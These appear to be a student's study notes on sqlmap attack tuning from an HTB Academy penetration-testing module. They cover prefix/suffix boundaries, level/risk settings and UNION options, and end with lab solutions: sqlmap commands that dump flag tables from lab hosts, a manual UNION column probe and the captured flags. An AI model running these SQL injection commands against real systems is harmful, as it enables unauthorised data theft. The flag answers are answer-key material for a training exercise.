# Attack Tuning

> HTB Academy – CPTS path | Module: SQLMap Essentials | Section: Attack Tuning

## 1. Anatomy of a Payload

Every payload sent to the target has two parts:

| Part | Example | Role |
|---|---|---|
| **Vector** | `UNION ALL SELECT 1,2,VERSION()` | The **core SQL code** actually executed |
| **Boundaries** | `<vector>-- -` (prefix + suffix) | Wraps the vector so it **injects correctly** into the vulnerable statement |

## 2. Prefix / Suffix (`--prefix`, `--suffix`)

- Used in **rare cases** where the default run doesn't cover the required enclosure
- `--prefix` and `--suffix` let you manually define the **static wrapper** around every vector

```bash
sqlmap -u "www.example.com/?q=test" --prefix="%'))" --suffix="-- -"
```

### Worked example

Vulnerable code:

```php
$query = "SELECT id,name,surname FROM users WHERE id LIKE (('" . $_GET["q"] . "')) LIMIT 0,1";
$result = mysqli_query($link, $query);
```

With `--prefix="%'))"` and `--suffix="-- -"`, the vector `UNION ALL SELECT 1,2,VERSION()` becomes:

```sql
SELECT id,name,surname FROM users WHERE id LIKE (('test%')) UNION ALL SELECT 1,2,VERSION()-- -')) LIMIT 0,1
```

- The prefix **closes off** the existing `LIKE (('` syntax
- The suffix **comments out** the rest of the original query (`-- -`)

## 3. Level / Risk (`--level`, `--risk`)

| Option | Range | Default | Controls |
|---|---|---|---|
| `--level` | 1–5 | 1 | How many **vectors + boundaries** are tried, based on **expectancy of success** (lower expectancy → needs higher level) |
| `--risk` | 1–3 | 1 | How many vectors are tried, based on **risk to the target** (e.g. data loss, DoS) |

### Seeing the difference (use `-v 3` to show `[PAYLOAD]` lines)

**Default (`--level=1`):**

```
[INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[PAYLOAD] 1) AND 2678=8644 AND (3836=3836
[PAYLOAD] 1 AND 7496=4313
[PAYLOAD] 1 AND 7036=6691-- DmQN
[PAYLOAD] 1') AND 9393=3783 AND ('SgYz'='SgYz
[PAYLOAD] 1' AND 6214=3411 AND 'BhwY'='BhwY
```

**`--level=5`:**

```
[INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[PAYLOAD] 1) AND 5907=7031-- AuiO
[PAYLOAD] 1) AND 7891=5700 AND (3236=3236
[PAYLOAD] 1')) AND 1049=6686 AND (('OoWT' LIKE 'OoWT
[PAYLOAD] 1'))) AND 4534=9645 AND ((('DdNs' LIKE 'DdNs
[PAYLOAD] 1%' AND 7681=3258 AND 'hPZg%'='hPZg
[PAYLOAD] 1")) AND 4540=7088 AND (("hUye"="hUye
[PAYLOAD] 1"))) AND 6823=7134 AND ((("aWZj"="aWZj
[PAYLOAD] 1" AND 7613=7254 AND "NMxB"="NMxB
[PAYLOAD] 1"="1" AND 3219=7390 AND "1"="1
[PAYLOAD] 1' IN BOOLEAN MODE) AND 1847=8795#
```

→ **Many more boundary variations** at `--level=5`.

### Effect of risk (`--risk=3`)

At `--level=5 --risk=3`, SQLMap also tests **DBMS-specific and riskier** payloads:

```
[INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (NOT)'
[INFO] testing 'PostgreSQL AND boolean-based blind - WHERE or HAVING clause (CAST)'
[INFO] testing 'Oracle AND boolean-based blind - WHERE or HAVING clause (CTXSYS.DRITHSX.SN)'
[INFO] testing 'MySQL < 5.0 boolean-based blind - ORDER BY, GROUP BY clause'
[INFO] testing 'SAP MaxDB boolean-based blind - Stacked queries'
[INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)'
```

### Payload count comparison

| Settings | Payloads per parameter |
|---|---|
| `--level=1 --risk=1` (default) | up to **72** |
| `--level=5 --risk=3` (max) | up to **7,865** |

### Guidance

- SQLMap is **already tuned** for common boundaries/vectors — don't touch `--level`/`--risk` casually, it **slows detection a lot**
- **Exception:** raise `--risk` when **`OR` payloads** are required (e.g. **login pages**)
- **Why `OR` is risky:** `OR` payloads can cause **DELETE/UPDATE**-type statements to actually modify data if the underlying query is a data-altering one — default risk avoids this

## 4. Advanced Tuning Switches

Used **only when needed** — not required in regular cases.

| Switch | Use case | Example |
|---|---|---|
| `--code=CODE` | TRUE/FALSE distinguishable by **HTTP status code** | `--code=200` |
| `--titles` | TRUE/FALSE distinguishable by **`<title>` tag content** | `--titles` |
| `--string=STRING` | A specific string appears **only in TRUE** responses | `--string=success` |
| `--text-only` | Strip HTML, compare only **visible text** (useful with dynamic/hidden content like `<script>`, `<style>`, `<meta>`) | `--text-only` |
| `--technique=TECH` | Restrict to specific **SQLi technique(s)** (see `BEUSTQ`) | `--technique=BEU` |

### 4.1 `--code`

```bash
sqlmap -u "<URL>" --code=200
```

- Useful on large/dynamic responses where TRUE = one HTTP code, FALSE = another (e.g. 200 vs 500)

### 4.2 `--titles`

```bash
sqlmap -u "<URL>" --titles
```

- Compares the **page `<title>`** instead of the whole response body

### 4.3 `--string`

```bash
sqlmap -u "<URL>" --string=success
```

- Fixates detection on the **presence of a known string** in TRUE responses

### 4.4 `--text-only`

```bash
sqlmap -u "<URL>" --text-only
```

- Removes HTML tags; compares only **visible text content**
- Good for pages with lots of **noisy hidden content**

### 4.5 `--technique`

```bash
# Only boolean-based, error-based, UNION — skip time-based blind and stacked queries
sqlmap -u "<URL>" --technique=BEU
```

- Use when e.g. **time-based blind** causes **response timeouts**, or you want to **force a specific** SQLi type
- Recall `BEUSTQ`: **B**oolean, **E**rror, **U**nion, **S**tacked, **T**ime, **Q**-inline

## 5. UNION SQLi Tuning

| Option | Purpose | Example |
|---|---|---|
| `--union-cols=N` | Manually set the **number of columns** (skip auto-detection) | `--union-cols=17` |
| `--union-char=CHAR` | Replace default "dummy" fill values (`NULL`/random int) with a **custom value** | `--union-char='a'` |
| `--union-from=TABLE` | Add a **`FROM <table>`** appendix to the UNION query (needed for some DBMSes, e.g. Oracle) | `--union-from=users` |

### Why these matter

- **`--union-cols`**: skip detection if you've already found the column count manually
- **`--union-char`**: default NULL/random-int fillers may not be **compatible with the query's expected data types/results** — override with something that fits
- **`--union-from`**: some DBMSes (notably **Oracle**) need a `FROM <table>` clause even in UNION injections
  - SQLMap may **fail to add this automatically** if it **hasn't detected the DBMS name yet**

```bash
# Specify exact column count
sqlmap -u "<URL>" --union-cols=17

# Custom fill value instead of NULL/random int
sqlmap -u "<URL>" --union-char='a'

# Add FROM clause for Oracle-style UNION injection
sqlmap -u "<URL>" --union-from=users
```

## 6. Key Takeaways

- A payload = **vector** (the SQL) + **boundaries** (prefix/suffix wrapper)
- `--prefix`/`--suffix` are for **rare, specific enclosure requirements**
- `--level` (1–5) = more **vectors/boundaries** tried; `--risk` (1–3) = more **risky vectors** tried
- Default settings (`level=1, risk=1`) are tuned for speed; **raising them slows scans a lot**
- Raise `--risk` specifically when **OR-based payloads** are needed (e.g. login forms)
- Fine-grained comparison switches (`--code`, `--titles`, `--string`, `--text-only`) help when **default response comparison is unreliable**
- `--technique` restricts testing to specific SQLi types — useful to **avoid timeouts** or **force a type**
- UNION tuning options (`--union-cols`, `--union-char`, `--union-from`) help when **auto-detection fails** or the DBMS has special requirements (e.g. Oracle's `FROM`)

## 7. Command Cheat Sheet

```bash
# Custom prefix/suffix
sqlmap -u "<URL>" --prefix="%'))" --suffix="-- -"

# Max thoroughness (slow)
sqlmap -u "<URL>" --level=5 --risk=3

# See payloads used at a given level (verbosity 3+)
sqlmap -u "<URL>" -v 3 --level=5

# Fix TRUE detection to an HTTP code
sqlmap -u "<URL>" --code=200

# Compare by page title
sqlmap -u "<URL>" --titles

# Compare by a known string
sqlmap -u "<URL>" --string=success

# Strip HTML, compare text only
sqlmap -u "<URL>" --text-only

# Restrict to boolean, error-based, UNION only
sqlmap -u "<URL>" --technique=BEU

# UNION tuning
sqlmap -u "<URL>" --union-cols=17
sqlmap -u "<URL>" --union-char='a'
sqlmap -u "<URL>" --union-from=users
```

## 8. To Revisit / Practice

- [ ] Run the same target at `--level=1` and `--level=5` with `-v 3`, diff the `[PAYLOAD]` lines
- [ ] Find a lab target (e.g. a login form) where raising `--risk` is actually necessary
- [ ] Try `--prefix`/`--suffix` against a deliberately "wrapped" injection point (e.g. `(('...'))`)
- [ ] Practice `--code`, `--titles`, `--string`, `--text-only` on a noisy/dynamic page and compare detection reliability
- [ ] Manually find a UNION column count, then confirm it with `--union-cols`
- [ ] Research an Oracle-based lab/example to understand `--union-from` in context
- [ ] Time a scan with `--technique=BEU` vs the full `BEUSTQ` default on the same target

Question 1
What's the contents of table flag5? (Case #5)
> sqlmap 'http://154.57.164.79:35461/case5.php?id=1'   --batch --random-agent   --level=1 --risk=3   --dump -T flag5 --no-cast   --flush-session
Answer : HTB{700_much_r15k_bu7_w0r7h_17}

Question 2
What's the contents of table flag6? (Case #6)
> sqlmap 'http://154.57.164.66:41559/case6.php?col=id' \
  --compressed \
  -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8' \
  -H 'Accept-Language: en-US,en;q=0.9' \
  -H 'Referer: http://154.57.164.66:41559/case6.php' \
  --batch --random-agent \
  --level=1 --risk=3 \
  --dump -T flag6 --no-cast \
  --flush-session \
  --prefix='`)'
answer : HTB{v1nc3_mcm4h0n_15_4570n15h3d}

Quesion 3
What's the contents of table flag7? (Case #7)

checking for the number of column
Browser: http://154.57.164.66:41559/case7.php?id=1%20UNION%20SELECT%20NULL,NULL,NULL,NULL,NULL--%20-
I keep adding null until i found the correct column number

> sqlmap 'http://154.57.164.66:41559/case7.php?id=1' \
  --batch --random-agent \
  --level=1 --risk=2 \
  --union-cols=5 \
  --dump -T flag7 --no-cast

Answer : HTB{un173_7h3_un173d}

